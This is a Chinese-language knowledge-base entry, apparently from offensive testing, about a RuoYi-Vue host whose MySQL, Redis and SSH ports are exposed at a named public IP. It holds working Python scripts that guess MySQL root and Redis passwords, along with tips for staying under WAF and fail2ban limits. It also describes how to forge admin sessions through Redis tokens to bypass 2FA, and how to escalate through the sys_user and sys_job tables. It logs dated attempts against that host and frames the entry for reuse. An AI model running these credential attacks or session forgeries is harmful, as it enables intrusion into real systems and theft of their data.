# RuoYi-Vue 主机 3306/6379/22 公网暴露（service-exposure）

## 0. 结论与价值
RuoYi-Vue 3.8.7 前后端所在主机同时暴露三张公网面：

| 端口 | 服务 | 本次实测 banner / 响应 | 在 RuoYi 里的角色 |
|---|---|---|---|
| 3306 | MySQL 8.4.11 | `J\x00\x00\x00\n8.4.11\x00...`（mysql_native_password / caching_sha2_password） | 业务库入口（sys_user / sys_role / sys_job） |
| 6379 | Redis（已开 requirepass） | `-NOAUTH Authentication required\r\n` | 登录 token 存储（login_tokens） |
| 22 | OpenSSH 10.0p2 Debian-13 | `SSH-2.0-OpenSSH_10.0p2 Debian-13\r\n` | 主机管理口 |

应用层登录/2FA 封死时，这三个口是最近的两条旁路：**拿 MySQL 口令 → 直插业务库/改权限/动定时任务**；**拿 Redis 口令 → 写登录 token 伪造管理员会话**。SSH 是服务器权限的常规口令/密钥面。

## 1. 前置条件
- 攻击机到目标 3306/6379/22 无网络过滤（本次测试出口 45.32.109.185 可直连）。
- 本机若挂代理或 TUN fake-IP，会伪造「连不上」，python 用裸 socket 或 `trust_env=False`，curl 用 `--noproxy "*"`。
- 目标确认是 RuoYi-Vue 系：前后端分离、接口前缀 `/prod-api/` 或 `/dev-api/`、登录页有 `/captchaImage`、客户端用 `Authorization: Bearer <uuid>`（或 `Admin-Token` cookie）。
- MySQL/Redis 均需有效口令才能进入数据面；Redis 已开 requirepass 时 NOAUTH 不是漏洞，只是「服务真实存在」的证明。

## 2. 复现步骤

### 2.1 先证通道：裸 socket 取三端口 banner
```python
import socket
TARGET = "43.128.72.154"
for port in (3306, 6379, 22):
    s = socket.socket(); s.settimeout(6)
    rc = s.connect_ex((TARGET, port)); banner = b""
    if rc == 0:
        try: banner = s.recv(256)
        except Exception: pass
    print(port, "connect_ex=", rc, "banner=", banner[:120])
    s.close()
```
判据：
- 3306 → 首包是二进制 MySQL 握手，含 `8.4.11` 与认证插件名。
- 6379 → `-NOAUTH Authentication required` 或 `+PONG`（未设口令）才算真 Redis；回 HTTP 头说明端口被反代占用。
- 22 → `SSH-2.0-...`。

### 2.2 MySQL 口令面（pymysql）
```python
import pymysql
TARGET, PORT, USER = "43.128.72.154", 3306, "root"
CAND = ["", "root", "123456", "password", "root123", "admin", "Aa123456", "P@ssw0rd", "12345678"]
for pw in CAND:
    try:
        c = pymysql.connect(host=TARGET, port=PORT, user=USER, password=pw,
                            connect_timeout=8, read_timeout=12)
        print("[HIT]", USER, "/", repr(pw))
        cur = c.cursor()
        for sql in ("SELECT VERSION(), CURRENT_USER(), @@hostname, @@datadir",
                    "SHOW DATABASES", "SELECT user, host, plugin FROM mysql.user"):
            try:
                cur.execute(sql); print(sql, cur.fetchall()[:20])
            except Exception as e:
                print(sql, "ERR", e)
        break
    except pymysql.err.OperationalError as e:
        print("[--]", repr(pw), e.args[0], str(e.args[1])[:110])
```
判据（关键，别混）：
- `(1045, "Access denied for user 'root'@'<你的出口IP>' (using password: YES)")` = 服务正常、口令错，可继续。回显里能看到来源 IP，说明已真正进入认证阶段。
- `2003 / 2013` = 连不上或连接被断（云安全组、防火墙、限速），不是口令问题。
- 成功 = 连接对象建立，`SELECT VERSION()` 有回显。命中后先只读，不要改数据。

字典按 RuoYi 部署习惯构造（框架默认 `application-druid.yml` 里的账号、运维常用弱口令、站点/项目名变体）。MySQL 原生无失败锁定，但仍应限速（每服务 ≤12 次、间隔 ≥1.2s），避免触发云 WAF。

### 2.3 Redis 口令面（raw RESP）
```python
import socket
TARGET, PORT = "43.128.72.154", 6379
def cmd(*args):
    out = b"*%d\r\n" % len(args)
    for a in args:
        b = a.encode() if isinstance(a, str) else a
        out += b"$%d\r\n" % len(b) + b + b"\r\n"
    return out
s = socket.socket(); s.settimeout(6); s.connect((TARGET, PORT))
print(s.recv(256))                      # -NOAUTH / +PONG / -DENIED
for pw in ["", "redis", "123456", "password", "root", "redis123"]:
    s.sendall(cmd("AUTH", pw)); print(repr(pw), s.recv(256))
s.close()
```
判据：
- 未认证首包 `-NOAUTH Authentication required` = 已设口令；`+PONG` = 未设口令，可直接用。
- `AUTH` 回 `+OK` = 命中；`-WRONGPASS` / `-ERR invalid password` = 口令错。
- `-DENIED Redis is running in protected mode...` = 未设口令但只允许本地，不是口令面，转 SSRF/本地文件写入思路。

### 2.4 SSH
- 仅取 banner 定性（`OpenSSH 10.0p2 Debian-13` 很新，不要把时间投在已知 n-day 上）。
- 口令/密钥才是面；连续失败约 5 次后目标可能转连接超时（fail2ban/限速），出现超时立即停表。

## 3. 拿到口令后的 RuoYi 专用路径（本次未验证，按目标版本再落地）
- **MySQL（业务库）**：
  - `sys_user` / `sys_role` / `sys_user_role` 改口令哈希与角色绑定 → 应用层提权。
  - `sys_job` 的 `invoke_target` 由 Quartz 反射调用，历史打法是用它触发 JNDI/静态方法调用；payload 与版本、依赖有关，先核对 `sys_job` 表结构与 Quartz 调用实现，再决定是否投递，勿盲打。
- **Redis（token 存储）**：
  - RuoYi-Vue 登录态是服务端 Redis 里的 token，客户端只持 uuid（`Authorization: Bearer <uuid>` / `Admin-Token`）。命中后可按目标版本的 key 前缀（常见 `login_tokens:<uuid>`）写入合法 LoginUser JSON，自造管理员会话，绕过登录与 2FA。
  - 必须先读一个真实登录产生的 key 结构（或从源码/版本确认序列化格式与 key 前缀），**不要盲写**；写错格式会被反序列化失败吞掉。

## 4. 本次实测结果（2026-11-06）
- 连通性：3306 connect_ex=0 且拿到 MySQL 8.4.11 真握手；6379 回 `-NOAUTH`；22 回 `SSH-2.0-OpenSSH_10.0p2 Debian-13`。
- MySQL：72 组 root 口令全部 `1045 Access denied ... @45.32.109.185`，未出现锁定。
- Redis：22 组常见口令 AUTH 全部 `-ERR/-WRONGPASS`。
- SSH：只取 banner，未做口令尝试。
- 结论：**暴露面成立（可直连、可认证），口令面未破**。本条的价值是「一旦口令泄露/存在弱口令，即可绕过应用层 2FA 直取后台/服务器权限」，复用时优先补齐口令字典与来源情报（配置泄露、备份、源码里的 DB 口令）。

## 5. 失败时的常见原因
1. `connect_ex != 0`：本机代理/TUN fake-IP 劫持；curl 加 `--noproxy "*"`，python 用裸 socket 或 `trust_env=False`。
2. 3306 能连但报 `Authentication plugin 'caching_sha2_password' cannot be loaded`：客户端太老；升级 pymysql 或改用 mysql-connector-python。
3. 6379 首包是 HTTP/其他协议：端口被反代或探针占用，不是真 Redis，按 banner 判断，不要按 Redis 打。
4. 6379 回 `-DENIED ... protected mode`：无口令但仅本地可用，不是远程口令面。
5. 连续失败后全部超时：fail2ban/云 WAF 介入，停表降速，换时间窗。
6. 1045 回显里的来源 IP 不是自己的出口：链路有 NAT/代理，记录真实出口便于溯源与白名单判断。

## 6. 关联条目
- 通用「暴露 MySQL/PostgreSQL/SSH 弱口令探测脚本」见 kb id=5（polarity=negative：在另一目标未命中）；本条补上 Redis 面与 RuoYi 语义，二者可配合使用。